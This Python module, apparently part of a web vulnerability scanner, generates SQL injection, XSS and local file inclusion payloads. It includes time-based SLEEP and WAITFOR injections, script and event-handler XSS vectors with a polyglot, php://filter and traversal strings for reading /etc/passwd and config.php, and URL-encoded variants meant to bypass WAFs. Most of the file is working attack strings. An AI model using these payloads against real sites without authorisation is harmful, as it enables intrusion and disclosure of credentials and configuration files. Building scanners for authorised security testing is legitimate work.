"""Static payload loading (Phase 1) and dynamic, feedback-driven payload
generation (Phase 5) for SQLi / XSS / LFI."""
import os
import random
import string
from typing import List, Dict

from payloads.encoder import encode_payload_list

_PAYLOAD_DIR = os.path.dirname(__file__)

_STATIC_FILES = {
    "sqli": "sqli_static.txt",
    "xss": "xss_static.txt",
    "lfi": "lfi_static.txt",
}


def _load(fname: str) -> List[str]:
    path = os.path.join(_PAYLOAD_DIR, fname)
    with open(path, "r", encoding="utf-8") as f:
        return [line.rstrip("\n") for line in f if line.strip() and not line.startswith("#")]


def load_static_payloads(modules: List[str], encode: bool = True) -> Dict[str, List[str]]:
    """v3.4 (F11): every module's static list is expanded with single/
    double URL-encoded variants (special-chars-only and all-chars modes)
    of each line, in addition to the plain payloads - a WAF/filter-bypass
    technique applied universally across sqli/xss/lfi, not just LFI.

    ``encode=False`` exposes the logical corpus for broad feedback mutation;
    the normal static phase keeps the default expanded behavior unchanged.
    """
    out = {}
    for m in modules:
        fname = _STATIC_FILES.get(m)
        if fname:
            raw = _load(fname)
            out[m] = encode_payload_list(raw) if encode else raw
    return out


def _rand_marker(n: int = 6) -> str:
    return "".join(random.choices(string.ascii_lowercase, k=n))


def generate_dynamic_sqli(baseline_avg_delay: float) -> List[str]:
    """Time-based payloads whose delay is tuned well above baseline so the
    anomaly is statistically unambiguous. NOTE: these are only ever used to
    find an initial CANDIDATE (see analyzer.is_time_based_payload) - actual
    confirmation happens via pipeline/time_based.py's multi-point
    correlation check, never from a single one of these alone."""
    delay = max(5, int(baseline_avg_delay * 4) + 5)
    payloads = [
        f"' OR SLEEP({delay})-- -",
        f"\" OR SLEEP({delay})-- -",
        f"' OR SLEEP({delay})#",
        # Numeric-string context variants avoid the empty-string short
        # circuit in targets such as DVWA's `id='$id'` query.  Keep both
        # quote-only and parenthesized quote forms; the trailing SQL comments
        # neutralize the application's closing quote/parenthesis.
        f"1' AND SLEEP({delay})#",
        f"1' AND SLEEP({delay})-- -",
        f"1') AND SLEEP({delay})#",
        f"1') AND SLEEP({delay})-- -",
        f'1" AND SLEEP({delay})#',
        f'1" AND SLEEP({delay})-- -',
        f'1") AND SLEEP({delay})#',
        f'1") AND SLEEP({delay})-- -',
        f"1) OR SLEEP({delay})-- -",
        f"1 OR SLEEP({delay})",
        f"1; WAITFOR DELAY '0:0:{delay}'--",
        f"' AND SLEEP({delay}) AND '1'='1",
        f"' OR pg_sleep({delay})-- -",
        f"1) AND SLEEP({delay})-- -",
    ]
    # Cross-cutting requirement: every generated vector receives all four
    # URL-encoding modes, not just the first SQLi template.
    return encode_payload_list(payloads)


def generate_dynamic_xss() -> List[str]:
    """v3.3: dropped the --oob-dependent variants (OOB detection was removed
    entirely - see CHANGELOG). These are plain, self-contained alert-based
    confirmation payloads only."""
    marker = _rand_marker()
    payloads = [
        f"<script>/*{marker}*/alert(String.fromCharCode(88,83,83))</script>",
        f"\"><svg/onload=alert('{marker}')>",
        f"'><img src=x onerror=alert('{marker}')>",
        f"<img src=x onerror=alert('{marker}')>",
    ]
    # v3.4 (D7): a couple of polyglot-style payloads for broader single-shot
    # context coverage (crafted to break out of several contexts at once).
    payloads += [
        f"jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */onerror=alert('{marker}') )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/<sVg/oNloAd=alert('{marker}')//>\\x3e",
        f"'\"><img src=x onerror=alert('{marker}')>",
    ]
    # Cross-cutting requirement: expand every dynamic XSS vector to all four
    # URL-encoding modes while retaining the raw vector.
    return encode_payload_list(payloads)


def generate_dynamic_lfi() -> List[str]:
    b64_filter = "php://filter/convert.base64-encode/resource="
    candidate_files = ["index.php", "config.php", "../config.php", "../../config.php",
                        "admin/config.php", "../includes/config.php"]
    # v3.4 (A2 design decision): /etc/passwd remains the primary, always-
    # present Linux confirmation target - tried via the wrapper too, not
    # just direct traversal - app-specific filenames above are the
    # secondary, deeper-disclosure goal once LFI is already confirmed.
    # v3.5 fix: previously only ONE fixed depth (3 levels of "../") was
    # tried for the wrapper's /etc/passwd target, unlike plain traversal
    # which sweeps many depths - now sweeps depth 1-10 here too.
    payloads = [b64_filter + ("../" * d) + "etc/passwd" for d in range(1, 11)]
    payloads += [b64_filter + f for f in candidate_files]
    payloads += [
        "data://text/plain;base64,PD9waHAgcGhwaW5mbygpOz8+",  # <?php phpinfo();?>
        "php://input",
        "/etc/passwd%00",
        "....//....//....//....//etc/passwd",
        "..%c0%af..%c0%af..%c0%afetc/passwd",
    ]
    # v3.4 (E8): "non-existent directory" long sanitization/truncation
    # bypass - a legacy technique relying on excessive "./" repetition to
    # defeat naive finite-iteration ".." stripping.
    payloads.append("non_existing_directory/../../../etc/passwd/" + ("./" * 2048))
    # Cross-cutting requirement: expand every dynamic LFI vector to all four
    # URL-encoding modes while retaining the wrapper/traversal variants above.
    return encode_payload_list(payloads)
